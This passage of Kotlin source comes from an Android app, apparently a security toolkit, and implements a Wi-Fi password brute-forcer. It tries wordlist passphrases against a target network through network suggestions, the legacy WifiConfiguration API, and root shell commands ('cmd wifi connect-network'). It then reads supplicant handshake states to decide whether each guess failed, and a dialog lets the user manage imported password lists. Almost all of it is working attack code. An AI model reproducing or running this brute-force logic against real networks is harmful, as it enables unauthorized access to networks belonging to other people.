private fun forgetSuggestion(suggestion: WifiNetworkSuggestion) {
    appWifiSuggestions.remove(suggestion)
}

private fun clearAppWifiSuggestions(wifiManager: WifiManager) {
    if (Build.VERSION.SDK_INT < Build.VERSION_CODES.Q) return
    val pending = synchronized(appWifiSuggestions) {
        appWifiSuggestions.toList().also { appWifiSuggestions.clear() }
    }
    if (pending.isEmpty()) return
    runCatching { wifiManager.removeNetworkSuggestions(pending) }
}

private fun prepareRadioForBrute(context: Context, wifiManager: WifiManager, cleanSsid: String) {
    clearAppWifiSuggestions(wifiManager)
    // The system only weighs a suggestion while it is free to pick a network, so drop whatever
    // the radio is on before the first attempt.
    runCatching { wifiManager.disconnect() }
    waitUntilLeftTarget(context, wifiManager, cleanSsid, timeoutMs = 8_000)
    Thread.sleep(800)
}

private fun settleAfterFailedAttempt(context: Context, wifiManager: WifiManager, cleanSsid: String) {
    clearAppWifiSuggestions(wifiManager)
    runCatching { wifiManager.disconnect() }
    waitUntilLeftTarget(context, wifiManager, cleanSsid, timeoutMs = 10_000)
    Thread.sleep(1_200)
}

private fun waitUntilLeftTarget(context: Context, wifiManager: WifiManager, cleanSsid: String, timeoutMs: Long) {
    val deadline = System.currentTimeMillis() + timeoutMs
    while (System.currentTimeMillis() < deadline) {
        if (!isBusyOnSsid(wifiManager, cleanSsid) && !isFullyConnectedToSsid(context, wifiManager, cleanSsid)) {
            Thread.sleep(400)
            if (!isBusyOnSsid(wifiManager, cleanSsid)) return
        }
        Thread.sleep(300)
    }
}

@androidx.annotation.RequiresApi(Build.VERSION_CODES.Q)
private class TargetConnectionWatcher(
    private val cleanSsid: String,
) : ConnectivityManager.NetworkCallback() {
    @Volatile
    private var connectedSinceMs: Long = -1L

    @Volatile
    private var targetNetwork: Network? = null

    override fun onCapabilitiesChanged(network: Network, networkCapabilities: NetworkCapabilities) {
        if (!networkCapabilities.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)) return
        val ssid = (networkCapabilities.transportInfo as? WifiInfo)?.ssid?.trim('"')
        if (ssid == cleanSsid) {
            targetNetwork = network
            if (connectedSinceMs < 0) connectedSinceMs = System.currentTimeMillis()
        }
    }

    override fun onLost(network: Network) {
        if (network == targetNetwork) {
            targetNetwork = null
            connectedSinceMs = -1L
        }
    }

    /** Milliseconds the target has been up, or -1 when it is not connected. */
    fun connectedForMs(now: Long = System.currentTimeMillis()): Long =
        if (connectedSinceMs < 0) -1L else now - connectedSinceMs
}

private fun testWifiPasswordDetailed(
    context: Context,
    wifiManager: WifiManager,
    ssid: String,
    password: String,
    useRoot: Boolean,
): WifiPasswordVerdict {
    val cleanSsid = ssid.trim('"')
    // A target that is already up accepted some credential. Never report that as a failure;
    // drop it first so the attempt stays attributable, but a connection that will not drop
    // still counts as a working password.
    if (isBusyOnSsid(wifiManager, cleanSsid) || isFullyConnectedToSsid(context, wifiManager, cleanSsid)) {
        settleAfterFailedAttempt(context, wifiManager, cleanSsid)
    }
    if (isFullyConnectedToSsid(context, wifiManager, cleanSsid)) {
        return WifiPasswordVerdict.SUCCESS
    }

    if (useRoot) {
        testPasswordViaRoot(context, wifiManager, cleanSsid, password)?.let { return it }
    }

    return when {
        Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q ->
            testPasswordViaSuggestion(context, wifiManager, cleanSsid, password)
        else ->
            if (testPasswordLegacy(wifiManager, cleanSsid, password)) {
                WifiPasswordVerdict.SUCCESS
            } else {
                WifiPasswordVerdict.WRONG
            }
    }
}

/**
 * Rooted devices can ask the platform itself to connect with the candidate credential
 * (`cmd wifi connect-network`, Android 11+). That is a real association attempt, so the
 * result is authoritative instead of depending on the suggestion engine choosing us.
 *
 * Returns `null` when the command is unavailable, so the caller falls back to suggestions.
 */
private fun testPasswordViaRoot(
    context: Context,
    wifiManager: WifiManager,
    cleanSsid: String,
    password: String,
): WifiPasswordVerdict? {
    val quotedSsid = WifiBruteRules.shellQuote(cleanSsid)
    val quotedPassword = WifiBruteRules.shellQuote(password)
    val previousIds = rootNetworkIds(cleanSsid)
    val (exitCode, output) = com.erikraft.tool.RootUtils.executeRootCommand(
        "cmd wifi connect-network $quotedSsid wpa2 $quotedPassword",
    )
    val unsupported = exitCode == 127 ||
        output.contains("Unknown command", ignoreCase = true) ||
        output.contains("Unknown option", ignoreCase = true) ||
        output.contains("not found", ignoreCase = true)
    if (unsupported) return null

    var sawAttempt = false
    var success = false
    val deadline = System.currentTimeMillis() + ROOT_ATTEMPT_TIMEOUT_MS
    while (System.currentTimeMillis() < deadline) {
        if (isFullyConnectedToSsid(context, wifiManager, cleanSsid)) {
            success = true
            break
        }
        val (_, status) = com.erikraft.tool.RootUtils.executeRootCommand("cmd wifi status")
        val lowered = status.lowercase()
        if (status.contains(cleanSsid) && lowered.contains("completed")) {
            success = true
            break
        }
        if (lowered.contains("associating") ||
            lowered.contains("authenticating") ||
            lowered.contains("four_way_handshake") ||
            lowered.contains("group_handshake")
        ) {
            sawAttempt = true
        }
        if (sawAttempt && lowered.contains("disconnected")) break
        Thread.sleep(600)
    }

    if (!success) {
        // Do not leave a saved profile holding a wrong password: it would keep being retried
        // and poison the next attempts (and the user's normal Wi-Fi usage).
        (rootNetworkIds(cleanSsid) - previousIds).forEach { id ->
            com.erikraft.tool.RootUtils.executeRootCommand("cmd wifi forget-network $id")
        }
        runCatching { wifiManager.disconnect() }
    }
    return WifiBruteRules.classify(connected = success, sawCompleted = false, sawAttempt = sawAttempt)
}

private fun rootNetworkIds(cleanSsid: String): Set<Int> {
    val (_, output) = com.erikraft.tool.RootUtils.executeRootCommand("cmd wifi list-networks")
    return WifiBruteRules.parseNetworkIds(output, cleanSsid)
}

private const val ROOT_ATTEMPT_TIMEOUT_MS = 25_000L

private fun testPasswordLegacy(wifiManager: WifiManager, cleanSsid: String, password: String): Boolean {
    var netId = -1
    var ok = false
    return try {
        @Suppress("DEPRECATION")
        val wifiConfig = android.net.wifi.WifiConfiguration().apply {
            SSID = "\"" + cleanSsid + "\""
            preSharedKey = "\"" + password + "\""
            allowedKeyManagement.set(android.net.wifi.WifiConfiguration.KeyMgmt.WPA_PSK)
            status = android.net.wifi.WifiConfiguration.Status.ENABLED
        }
        @Suppress("DEPRECATION")
        netId = wifiManager.addNetwork(wifiConfig)
        if (netId == -1) return false
        @Suppress("DEPRECATION")
        wifiManager.disconnect()
        Thread.sleep(500)
        @Suppress("DEPRECATION")
        if (!wifiManager.enableNetwork(netId, true)) return false
        @Suppress("DEPRECATION")
        wifiManager.reconnect()
        val deadline = System.currentTimeMillis() + 18_000
        var stableSince = -1L
        while (System.currentTimeMillis() < deadline) {
            val info = wifiManager.connectionInfo
            val good = info != null &&
                info.networkId == netId &&
                info.ssid?.trim('"') == cleanSsid &&
                info.supplicantState == SupplicantState.COMPLETED
            if (good) {
                if (stableSince < 0) stableSince = System.currentTimeMillis()
                if (System.currentTimeMillis() - stableSince >= 1_500) {
                    ok = true
                    break
                }
            } else {
                stableSince = -1L
            }
            Thread.sleep(300)
        }
        ok
    } catch (_: Exception) {
        false
    } finally {
        if (netId != -1 && !ok) {
            runCatching {
                @Suppress("DEPRECATION")
                wifiManager.removeNetwork(netId)
                @Suppress("DEPRECATION")
                wifiManager.saveConfiguration()
            }
            runCatching { wifiManager.disconnect() }
        }
    }
}

@androidx.annotation.RequiresApi(Build.VERSION_CODES.Q)
private fun testPasswordViaSuggestion(
    context: Context,
    wifiManager: WifiManager,
    cleanSsid: String,
    password: String,
): WifiPasswordVerdict {
    val connectivityManager =
        context.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
    var suggestion: WifiNetworkSuggestion? = null
    var watcher: TargetConnectionWatcher? = null
    var attempted = false
    var success = false
    // A suggestion that the system ignores never proves the password wrong. Watch the
    // supplicant while we wait so the caller can tell "wrong password" from "not attempted".
    var sawAttempt = false
    var sawCompleted = false
    try {
        clearAppWifiSuggestions(wifiManager)
        Thread.sleep(300)
        if (isBusyOnSsid(wifiManager, cleanSsid) || isFullyConnectedToSsid(context, wifiManager, cleanSsid)) {
            runCatching { wifiManager.disconnect() }
            waitUntilLeftTarget(context, wifiManager, cleanSsid, 8_000)
        }
        val builder = WifiNetworkSuggestion.Builder()
            .setSsid(cleanSsid)
            .setWpa2Passphrase(password)
            .setIsAppInteractionRequired(false)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            builder.setPriority(Int.MAX_VALUE)
        }
        val candidate = builder.build()
        val addStatus = wifiManager.addNetworkSuggestions(listOf(candidate))
        // A duplicate is this exact suggestion already registered; it is still testable.
        if (addStatus == WifiManager.STATUS_NETWORK_SUGGESTIONS_SUCCESS ||
            addStatus == WifiManager.STATUS_NETWORK_SUGGESTIONS_ERROR_ADD_DUPLICATE
        ) {
            suggestion = candidate
            rememberSuggestion(candidate)
            attempted = true
            val targetWatcher = TargetConnectionWatcher(cleanSsid)
            watcher = targetWatcher
            val request = NetworkRequest.Builder()
                .addTransportType(NetworkCapabilities.TRANSPORT_WIFI)
                .build()
            runCatching { connectivityManager.registerNetworkCallback(request, targetWatcher) }

            val deadline = System.currentTimeMillis() + 25_000
            var stableSince = -1L
            while (System.currentTimeMillis() < deadline) {
                val connected = (targetWatcher.connectedForMs() >= 0L) ||
                    isFullyConnectedToSsid(context, wifiManager, cleanSsid)
                if (connected) {
                    if (stableSince < 0) stableSince = System.currentTimeMillis()
                    if (System.currentTimeMillis() - stableSince >= 1_200) {
                        success = true
                        break
                    }
                } else {
                    stableSince = -1L
                }
                // SupplicantState is the only signal that proves the radio tried this network.
                // It requires location access; without it the SSID reads as "<unknown ssid>"
                // and the attempt stays inconclusive, which is the honest answer.
                val info = runCatching { wifiManager.connectionInfo }.getOrNull()
                if (info != null && info.ssid?.trim('"') == cleanSsid) {
                    when (info.supplicantState) {
                        SupplicantState.COMPLETED -> sawCompleted = true
                        SupplicantState.ASSOCIATING,
                        SupplicantState.ASSOCIATED,
                        SupplicantState.AUTHENTICATING,
                        SupplicantState.FOUR_WAY_HANDSHAKE,
                        SupplicantState.GROUP_HANDSHAKE,
                        -> sawAttempt = true
                        else -> Unit
                    }
                }
                Thread.sleep(250)
            }
        }
    } catch (_: Exception) {
        success = false
    } finally {
        watcher?.let { w ->
            runCatching { connectivityManager.unregisterNetworkCallback(w) }
        }
        // The system can finish associating at the very edge of the window; check once more
        // before tearing the suggestion down, or a working password is discarded as failed.
        if (attempted && !success) {
            success = (watcher?.connectedForMs() ?: -1L) >= 0L ||
                isFullyConnectedToSsid(context, wifiManager, cleanSsid)
        }
        if (!success) {
            suggestion?.let { s ->
                runCatching { wifiManager.removeNetworkSuggestions(listOf(s)) }
                forgetSuggestion(s)
            }
            clearAppWifiSuggestions(wifiManager)
            runCatching { wifiManager.disconnect() }
        }
    }
    return WifiBruteRules.classify(success, sawCompleted, sawAttempt)
}

@Composable
private fun BrutePasswordDialog(
    passwordGroups: MutableList<PasswordGroup>,
    onImport: () -> Unit,
    onDismiss: () -> Unit,
    onSave: () -> Unit
) {
    Dialog(
        onDismissRequest = onDismiss,
        properties = DialogProperties(dismissOnClickOutside = true)
    ) {
        Surface(
            modifier = Modifier.fillMaxWidth(),
            shape = RoundedCornerShape(28.dp),
            color = MaterialTheme.colorScheme.surfaceContainerHighest,
            tonalElevation = 8.dp
        ) {
            Column(
                modifier = Modifier.padding(20.dp),
                verticalArrangement = Arrangement.spacedBy(12.dp)
            ) {
                Row(
                    modifier = Modifier.fillMaxWidth(),
                    verticalAlignment = Alignment.CenterVertically,
                    horizontalArrangement = Arrangement.SpaceBetween
                ) {
                    Text(
                        text = stringResource(R.string.wifi_brute_force_passwords),
                        style = MaterialTheme.typography.headlineSmall,
                        fontWeight = FontWeight.Bold
                    )
                    DolphyIconButton(onClick = onImport) {
                        Icon(Icons.Filled.Add, contentDescription = stringResource(R.string.wifi_import_passwords), tint = MaterialTheme.colorScheme.primary)
                    }
                }

                Text(
                    text = stringResource(R.string.wifi_brute_force_desc),
                    style = MaterialTheme.typography.bodySmall,
                    color = MaterialTheme.colorScheme.onSurfaceVariant
                )

                Surface(
                    modifier = Modifier
                        .fillMaxWidth()
                        .height(240.dp),
                    shape = RoundedCornerShape(12.dp),
                    color = MaterialTheme.colorScheme.surfaceVariant.copy(alpha = 0.5f)
                ) {
                    LazyColumn(
                        modifier = Modifier.padding(vertical = 4.dp),
                        contentPadding = PaddingValues(4.dp),
                        verticalArrangement = Arrangement.spacedBy(4.dp)
                    ) {
                        itemsIndexed(passwordGroups, key = { _, group -> group.name }) { index, group ->
                            val count = group.passwords.size
                            val validCount = group.passwords.count { it.length >= 8 }
                            val canDismiss = group.isImported

                            val dismissState = rememberSwipeToDismissBoxState(
                                confirmValueChange = { value ->
                                    if (canDismiss && value == SwipeToDismissBoxValue.EndToStart) {
                                        passwordGroups.removeAt(index)
                                        onSave()
                                        true
                                    } else false
                                }
                            )
                            Box(modifier = Modifier.clip(RoundedCornerShape(12.dp))) {
                                SwipeToDismissBox(
                                    state = dismissState,
                                    backgroundContent = {
                                        if (canDismiss) {
                                            Box(
                                                modifier = Modifier
                                                    .fillMaxSize()
                                                    .clip(RoundedCornerShape(12.dp))
                                                    .background(Color(0xFFFF5252)),
                                                contentAlignment = Alignment.CenterEnd
                                            ) {
                                                Icon(
                                                    Icons.Default.Delete,
                                                    contentDescription = stringResource(R.string.cd_delete),
                                                    tint = Color.White,
                                                    modifier = Modifier.padding(end = 24.dp)
                                                )
                                            }
                                        }
                                    },
                                    enableDismissFromStartToEnd = false,
                                    enableDismissFromEndToStart = canDismiss,
                                ) {
                                MaterialCard(
                                    modifier = Modifier.fillMaxWidth(),
                                    accentColor = if (group.selected) MaterialTheme.colorScheme.primary else MaterialTheme.colorScheme.onSurface.copy(alpha = 0.3f),
                                    cornerRadius = 12.dp,
                                    contentPadding = 0.dp
                                ) {
                                    Row(
                                        modifier = Modifier
                                            .fillMaxWidth()
                                            .padding(12.dp),
                                        verticalAlignment = Alignment.CenterVertically,
                                        horizontalArrangement = Arrangement.spacedBy(12.dp)
                                    ) {
                                        Checkbox(
                                            checked = group.selected,
                                            onCheckedChange = {
                                                group.selected = it
                                                onSave()
                                            }
                                        )
                                        Column(modifier = Modifier.weight(1f)) {
                                            Text(
                                                text = group.name,
                                                style = MaterialTheme.typography.titleMedium,
                                                fontWeight = FontWeight.Bold,
                                                color = MaterialTheme.colorScheme.onSurface
                                            )
                                            Text(
                                                text = stringResource(R.string.wifi_passwords_count, count, validCount),
                                                style = MaterialTheme.typography.bodySmall,
                                                color = MaterialTheme.colorScheme.onSurfaceVariant
                                            )
                                        }
                                        if (group.isImported) {
                                            Text(
                                                text = "imported",
                                                style = MaterialTheme.typography.labelSmall,
                                                color = MaterialTheme.colorScheme.primary
                                            )
                                        }
                                    }
                                }
                            }
                            }
                        }
                    }
                }

                Row(
                    modifier = Modifier.fillMaxWidth(),
                    horizontalArrangement = Arrangement.End
                ) {
                    com.erikraft.tool.AccentButton(onClick = onDismiss) {
                        Text(stringResource(R.string.cd_close))
                    }
                }
            }
        }
    }
}
